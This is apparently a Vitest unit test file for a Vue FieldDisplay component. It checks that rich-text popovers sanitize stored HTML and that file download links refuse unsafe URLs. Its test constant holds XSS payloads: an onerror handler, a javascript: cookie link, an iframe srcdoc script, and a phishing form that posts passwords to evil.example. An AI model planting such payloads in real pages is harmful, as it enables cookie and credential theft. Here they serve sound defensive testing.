// @vitest-environment jsdom
/**
 * jsdom instead of happy-dom: the popover markup goes through DOMPurify, which does not
 * support happy-dom (see test/unit/utils/html-sanitizer.spec.ts).
 */
import { describe, it, expect, vi, afterEach } from 'vitest';
import { mount } from '@vue/test-utils';
import FieldDisplay from '@/components/FieldDisplay.vue';

// A no-op tooltip directive so the template's v-tooltip usages resolve during mount.
const tooltip = { mounted() {}, updated() {}, unmounted() {} };

// Renders activator and content at once, like an opened Directus v-menu.
const VMenuStub = {
  template: '<div class="v-menu-stub"><slot name="activator" :toggle="() => {}" /><slot /></div>',
};

const RICH_TEXT_FIELD = { field: 'body', type: 'text', interface: 'input-rich-text-html' };

/** Payload verified live in the "Add Existing" selector (phishing form, overlay, script URL, srcdoc). */
const STORED_PAYLOAD =
  '<p>Quarterly report with a long introduction</p>' +
  '<img src="x" onerror="alert(1)">' +
  '<a href="javascript:alert(document.cookie)">Open report</a>' +
  '<iframe srcdoc="<script>parent.alert(1)</script>"></iframe>' +
  '<form action="https://evil.example/collect"><input type="password" name="password"><button>Confirm</button></form>' +
  '<div style="position:fixed;inset:0;z-index:2147483647">Session expired</div>';

function mountRichText(value: string, maxLength = 10) {
  return mount(FieldDisplay, {
    props: { value, field: 'body', fieldInfo: RICH_TEXT_FIELD, maxLength },
    global: {
      directives: { tooltip },
      stubs: {
        'v-menu': VMenuStub,
        'v-button': true,
        'v-icon': true,
        'v-chip': true,
        'v-dialog': true,
      },
    },
  });
}

describe('FieldDisplay.vue rich text', () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('never parses the stored value through innerHTML of a live-document element', () => {
    const innerHtmlSetter = vi.spyOn(Element.prototype, 'innerHTML', 'set');

    mountRichText(STORED_PAYLOAD);

    // v-html legitimately sets innerHTML on a live element, but only with sanitized markup.
    const liveDocumentParses = innerHtmlSetter.mock.calls.filter(
      ([markup], index) =>
        String(markup).includes('onerror') &&
        (innerHtmlSetter.mock.contexts[index] as Element).ownerDocument === document,
    );
    expect(liveDocumentParses).toHaveLength(0);
  });

  it('shows the truncated visible text in the cell', () => {
    const wrapper = mountRichText(STORED_PAYLOAD);

    expect(wrapper.find('.wysiwyg-field .field-value').text()).toBe('Quarterly ...');
  });

  it('renders only sanitized markup in the full-content popover', () => {
    const wrapper = mountRichText(STORED_PAYLOAD);
    const content = wrapper.find('.wysiwyg-content').element;

    expect(content.querySelector('form, input, button, iframe, script, [style], [onerror]')).toBeNull();
    expect(content.querySelector('a')?.hasAttribute('href')).toBe(false);
    expect(content.textContent).toContain('Session expired');
  });

  it('keeps benign rich text in the popover', () => {
    const wrapper = mountRichText(
      '<p>Intro with <strong>bold</strong> text</p><a href="https://example.com/doc">Doc</a>',
    );
    const content = wrapper.find('.wysiwyg-content');

    expect(content.find('strong').text()).toBe('bold');
    expect(content.find('a').attributes()).toMatchObject({
      href: 'https://example.com/doc',
      target: '_blank',
      rel: 'noopener noreferrer',
    });
  });

  it('does not offer the popover for short content', () => {
    const wrapper = mountRichText('<p>Short</p>', 100);

    expect(wrapper.find('.wysiwyg-content').exists()).toBe(false);
    expect(wrapper.find('.wysiwyg-field .field-value').text()).toBe('Short');
  });
});

describe('FieldDisplay.vue file download', () => {
  const FILE_ID = '0b5c1f2e-3a4d-4e5f-8a9b-0c1d2e3f4a5b';
  const FILE_FIELD = { field: 'attachment', type: 'uuid', interface: 'file' };

  afterEach(() => {
    vi.restoreAllMocks();
  });

  function mountFile(value: unknown) {
    return mount(FieldDisplay, {
      props: { value: value as string, field: 'attachment', fieldInfo: FILE_FIELD },
      global: {
        directives: { tooltip },
        stubs: {
          'v-button': { emits: ['click'], template: `<button class="v-button" @click="$emit('click', $event)"><slot /></button>` },
          'v-icon': true,
        },
      },
    });
  }

  function spyOnNavigation() {
    const open = vi.spyOn(window, 'open').mockImplementation(() => null);
    const clicked: Array<{ href: string; download: string }> = [];
    vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(function (this: HTMLAnchorElement) {
      clicked.push({ href: this.href, download: this.download });
    });
    return { open, clicked };
  }

  it('downloads a Directus file through a same-origin asset link', async () => {
    const { open, clicked } = spyOnNavigation();

    await mountFile(FILE_ID).find('button.v-button').trigger('click');

    expect(clicked).toEqual([{ href: `${window.location.origin}/assets/${FILE_ID}?download`, download: 'download' }]);
    expect(open).not.toHaveBeenCalled();
  });

  it.each([
    ['https://evil.example/file.pdf', 'https://evil.example/file.pdf'],
    ['//evil.example/file.pdf', `${window.location.protocol}//evil.example/file.pdf`],
  ])('opens the external URL %j in a new tab instead of navigating the editor', async (value, expected) => {
    const { open, clicked } = spyOnNavigation();

    await mountFile(value).find('button.v-button').trigger('click');

    expect(open).toHaveBeenCalledWith(expected, '_blank', 'noopener,noreferrer');
    expect(clicked).toEqual([]);
  });

  it.each(['httpx://evil.example/file.pdf', 'javascript:alert(1)'])('ignores the non-http(s) value %j', async (value) => {
    const { open, clicked } = spyOnNavigation();

    await mountFile(value).find('button.v-button').trigger('click');

    expect(open).not.toHaveBeenCalled();
    expect(clicked).toEqual([]);
  });
});
